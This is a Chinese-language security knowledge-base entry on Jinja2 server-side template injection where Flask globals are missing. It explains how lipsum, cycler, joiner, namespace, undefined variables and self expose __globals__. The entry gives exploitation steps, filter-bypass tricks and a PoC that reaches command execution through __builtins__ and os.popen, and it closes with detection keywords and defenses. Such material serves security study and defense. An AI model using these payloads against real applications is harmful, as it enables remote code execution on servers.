---
id: web-python-ssti-jinja2-template-limited-globals-undefined-self
title: Jinja2 SSTI 受限上下文取 __globals__：Template 无 Flask 全局时用 lipsum/cycler/joiner/namespace、Undefined 与 self
type: scenario
domain: web
path: web/python/ssti
technique: jinja2-limited-context-globals-gadget
aliases:
- Jinja2 Template 无全局变量
- lipsum __globals__
- cycler joiner namespace __globals__
- Undefined __init__ __globals__
- self TemplateReference __globals__
tags:
- python
- jinja2
- flask
- ssti
- template
- globals
- undefined
- gadget
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V833
  verified_at: '2026-11-15T22:41:50+08:00'
  notes: 已对照原文（正文引用外链图片未随文下载，按文字与代码核对）：Template 仅内置 range/dict/lipsum/cycler/joiner/namespace、无 Flask 全局，lipsum/cycler.__init__/joiner.__init__/namespace.__init__ 取 __globals__ 与 Undefined.__init__、self.__init__(TemplateReference) gadget 均与原文一致；range/dict 无 __globals__ 的坑点正确；dedup_review 与 flask-globals-rce 区分成立（裸 Template/Undefined/self vs Flask 全局注入）；原文未声明受影响版本，不设 affected_versions；未本机复现。
---

## 一句话结论

当 SSTI 渲染走 `jinja2.Template(...)`（不经过 Flask 的 `render_template*`，`config`/`request`/`session`/`g`/`url_for` 全部是 Undefined）时，仍可用 Jinja2 内置的 `lipsum` 函数和 `cycler`/`joiner`/`namespace` 类的 `__init__` 取到 `__globals__`；此外任意未定义变量（Undefined 实例）与模板内置 `self`（TemplateReference）的 `__init__` 也带 `__globals__`（含 `__builtins__`/`sys`），据此可继续用 `__builtins__['eval']`/`__import__` 拼出 RCE 链。

## 原理

- Jinja2 表达式求值时先查模板上下文，再查 `Environment.globals`。Flask 的 `render_template`/`render_template_string` 会把 `config/request/session/g/url_for/get_flashed_messages` 更新进 `jinja_env.globals`；而直接 `jinja2.Template(f"...")` 时没有这层注入，这些名字解析为 `Undefined`。
- Jinja2 自身默认全局只有 `range`、`dict`、`lipsum`、`cycler`、`joiner`、`namespace`。其中 `range`、`dict` 是类型（type），没有 `__globals__`；`lipsum` 是普通 Python 函数，`cycler`/`joiner`/`namespace` 是 Python 类，其 `__init__` 是普通函数，都带 `__globals__`，指向定义它们的 `jinja2.utils` 模块全局字典（含 `__builtins__`，部分含 `os`）。
- 模板中访问未定义名字得到 `jinja2.runtime.Undefined` 实例；`Undefined.__init__` 是从类上取到的绑定方法，其 `__globals__` 是 `jinja2.runtime` 模块全局（含 `__builtins__`、`sys`）。因此 `{{任意未定义名.__init__.__globals__}}` 也能作为 gadget。
- 模板内置 `self` 是 `jinja2.runtime.TemplateReference` 实例，`self.__init__.__globals__` 同样暴露 `jinja2.runtime` 全局。
- 拿到 `__globals__` 后可取 `__builtins__`（模块或字典），再 `['eval']`/`['__import__']` 执行 `__import__('os').popen('id').read()`；这解释了为什么“没有 Flask 全局变量”并不等于 SSTI 不可利用。
- `range`/`dict` 没有 `__globals__` 是选链时的常见坑：只有函数与方法拥有该属性。

## 触发条件

- 用户输入进入 Jinja2 模板源码并被执行（`Template(f-string)`、`render_template_string`、模板文件可写等）。
- 未使用 `SandboxedEnvironment`，或沙箱未拦截 `__globals__`/`__builtins__`/`__subclasses__`。
- 目标只需要能访问 Jinja2 内置函数/类，不要求存在 Flask 注入的全局对象。

## 利用步骤

1. 判断渲染上下文：`{{config}}`、`{{request}}` 返回空/Undefined 说明是裸 Jinja2 `Template` 或 Flask 全局被移除；`{{lipsum}}` 回显函数地址说明内置全局可用。
2. 逐个尝试取 `__globals__`：
   - `{{lipsum["__globals__"]}}`
   - `{{cycler.__init__["__globals__"]}}`
   - `{{joiner.__init__["__globals__"]}}`
   - `{{namespace.__init__["__globals__"]}}`
   - `{{someUndefinedVar.__init__["__globals__"]}}`
   - `{{self.__init__["__globals__"]}}`
3. 在返回的字典里找 `__builtins__`/`os`/`sys`；用 `{{lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read()}}` 或 `['eval']` 执行命令。
4. 如果点号/中括号被过滤，改用 `|attr('__globals__')`、`|attr('__getitem__')(...)`。

## PoC

```jinja2
{# 裸 Template 上下文：Flask 全局不可用 #}
{{lipsum["__globals__"]}}
{{cycler.__init__["__globals__"]}}
{{joiner.__init__["__globals__"]}}
{{namespace.__init__["__globals__"]}}
{{undefined_name.__init__["__globals__"]}}
{{self.__init__["__globals__"]}}

{# 从 __builtins__ 执行命令 #}
{{lipsum.__globals__["__builtins__"]["__import__"]("os").popen("id").read()}}
```

原文在 `render_template`/`render_template_string` 场景还列出可用的 Flask 全局方法链：`config.__init__`/`config.from_pyfile`、`request.__init__`/`request._get_file_stream`/`request.close`、`session.__init__`、`g.get`/`g.pop`、`url_for`、`get_flashed_messages`，其 `__globals__` 分别含 `__builtins__`（部分含 `os`/`sys`）。

## 变体与关联

- 关联：`web-python-ssti-jinja2-flask-globals-rce`（Flask 全局对象存在时的主链）；`web-python-ssti-jinja2-current-app-config-recovery`（全局被移除时经 get_flashed_messages/url_for 恢复 current_app）。
- 变体：Jinja2 版本差异会改变 `Undefined`/`TemplateReference` 的 repr 与可访问属性，先回显确认；沙箱环境中这些 `__globals__` 可能被拦截。
- 边界：模板只把输入当变量数据（`{{ id }}`）时不构成 SSTI；仅内置全局可用时仍需未沙箱化。

## 检测与防御

- 检测：请求模板中出现 `__globals__`、`__builtins__`、`lipsum`、`cycler`、`joiner`、`namespace`、`self.__init__`、`Undefined` 等组合。
- 防御：不要用 `Template()`/`render_template_string` 渲染用户输入；必须动态模板时使用 SandboxedEnvironment 并限制 `__globals__`/`__builtins__`/属性访问；最小权限运行。
